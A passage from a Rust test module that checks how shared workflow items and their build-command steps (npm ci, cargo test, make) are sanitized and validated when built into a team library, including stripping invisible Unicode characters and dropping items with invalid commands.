                vec![(Uuid::from_u128(1), json!({"name": "L", "prompt": "p"}))],
            ),
            ("runners".to_string(), vec![(Uuid::from_u128(2), wire)]),
            (
                "snippets".to_string(),
                vec![(Uuid::from_u128(3), json!({"name": "S", "text": "t"}))],
            ),
        ]);
        let library = team_library(&items);
        assert!(library.workflows.is_empty());
        assert_eq!(library.snippets.len(), 1);
        assert_eq!(library.loops.len(), 1);
        assert_eq!(library.runners.len(), 1);
        assert!(team_library(&BTreeMap::new()).workflows.is_empty());
    }

    #[test]
    fn what_a_team_copy_carries_beyond_its_content_does_not_reach_the_library() {
        let carrying = item("Nightly");
        let bare = WorkflowItem {
            project_key: None,
            isolation: Isolation::default(),
            on_pass: OnPass::default(),
            task_on_changes: false,
            after: None,
            ..item("Nightly")
        };
        assert_eq!(
            team_library(&team(vec![(Uuid::from_u128(1), data(&carrying))])),
            team_library(&team(vec![(Uuid::from_u128(1), data(&bare))]))
        );
    }

    #[test]
    fn a_git_librarys_parser_never_fills_workflows() {
        let parsed = parse_library(
            "[[workflows]]\nname = \"Nightly\"\nprompt = \"go\"\n\n[[snippets]]\nname = \"S\"\n",
        )
        .expect("parses");
        assert!(parsed.workflows.is_empty());
        assert_eq!(parsed.snippets.len(), 1);
    }

    // --- command steps ---

    fn command_item(n: u128, text: &str, before: CommandSlot) -> WorkflowCommandItem {
        WorkflowCommandItem {
            id: Uuid::from_u128(n),
            name: format!("Step {n}"),
            command: text.to_string(),
            before,
            timeout_minutes: 25,
            stop_on_failure: n % 2 == 1,
        }
    }

    /// `item` with a command in each slot.
    fn with_commands(name: &str) -> WorkflowItem {
        WorkflowItem {
            commands: vec![
                command_item(0xc1, "npm ci", CommandSlot::Author),
                command_item(
                    0xc2,
                    "cargo test\ncargo clippy",
                    CommandSlot::Review { id: REVIEW },
                ),
                command_item(0xc3, "./notify.sh", CommandSlot::End),
            ],
            ..item(name)
        }
    }

    #[test]
    fn sharing_a_workflow_leaves_its_commands_in() {
        let sent = team_share_data(Collection::Workflows, data(&with_commands("Nightly")));
        let team: WorkflowItem = serde_json::from_value(sent.clone()).unwrap();
        assert_eq!(team.commands, with_commands("Nightly").commands);
        assert_eq!(team.commands.len(), 3);
        // Still only the member's own settings come out: sharing twice is once.
        assert_eq!(team_share_data(Collection::Workflows, sent.clone()), sent);
        assert!(!sent.as_object().unwrap().contains_key("project_key"));
        // A workflow with none still sends no key for them.
        let bare = team_share_data(Collection::Workflows, data(&item("Nightly")));
        assert!(!bare.as_object().unwrap().contains_key("commands"));
    }

    #[test]
    fn a_team_library_carries_the_commands_as_sanitized_text() {
        let mut item = with_commands("Nightly");
        item.commands[0].name = "  Install\u{202e}  ".to_string();
        item.commands[0].command = "npm\u{200b} ci\r\nnpm run build".to_string();
        let library = team_library(&team(vec![(Uuid::from_u128(1), data(&item))]));
        let content = &library.workflows[0].content;
        assert_eq!(content.commands.len(), 3);
        // The name is sanitized and trimmed, the text only sanitized.
        assert_eq!(content.commands[0].name, "Install");
        assert_eq!(content.commands[0].command, "npm ci\nnpm run build");
        assert_eq!(content.commands[1].command, "cargo test\ncargo clippy");
        assert_eq!(
            content.commands[1].before,
            CommandSlot::Review { id: REVIEW }
        );
        assert_eq!(content.commands[2].before, CommandSlot::End);
        assert_eq!(content.commands[1].timeout_minutes, 25);
        assert!(content.commands[0].stop_on_failure && !content.commands[1].stop_on_failure);
        assert_eq!(content.commands[0].id, Uuid::from_u128(0xc1));
        // It is what the library of the same item with none reads as, plus them.
        let without = team_library(&team(vec![(
            Uuid::from_u128(1),
            data(&self::item("Nightly")),
        )]));
        assert_ne!(library.workflows[0].content, without.workflows[0].content);
        assert!(without.workflows[0].content.commands.is_empty());
    }

    #[test]
    fn an_item_with_a_command_that_cannot_be_approved_vanishes_from_the_library() {
        let bad_commands: Vec<(&str, Vec<WorkflowCommandItem>)> = vec![
            (
                "blank",
                vec![command_item(0xc1, "  \n\t", CommandSlot::Author)],
            ),
            (
                "blank once sanitized",
                vec![command_item(0xc1, "\u{202e}\u{200b} ", CommandSlot::End)],
            ),
            (
                "a review the item does not have",
                vec![command_item(
                    0xc1,
                    "make",
                    CommandSlot::Review {
                        id: Uuid::from_u128(0x99),
                    },
                )],
            ),
            (
                "two with one id",
                vec![
                    command_item(0xc1, "make", CommandSlot::Author),
                    command_item(0xc1, "make test", CommandSlot::End),
                ],
            ),
            ("no id", vec![command_item(0, "make", CommandSlot::Author)]),
            (
                "more than the most",
                (1..=11)
                    .map(|n| command_item(n, "make", CommandSlot::End))
                    .collect(),
            ),
        ];
        for (what, commands) in bad_commands {
            let item = WorkflowItem {
                commands,
                ..item("Nightly")
            };
            let library = team_library(&team(vec![
                (Uuid::from_u128(1), data(&item)),
                named(2, "Kept"),
            ]));
            let names: Vec<_> = library.workflows.iter().map(|w| w.name.as_str()).collect();
            assert_eq!(names, vec!["Kept"], "{what}");
            assert_eq!(library.discarded, 0, "as any unreadable item is: {what}");
        }
        // The most there may be is read.
        let item = WorkflowItem {
            commands: (1..=10)
                .map(|n| command_item(n, "make", CommandSlot::End))
                .collect(),
            ..item("Nightly")
        };
        let library = team_library(&team(vec![(Uuid::from_u128(1), data(&item))]));
        assert_eq!(library.workflows[0].content.commands.len(), 10);
    }
}
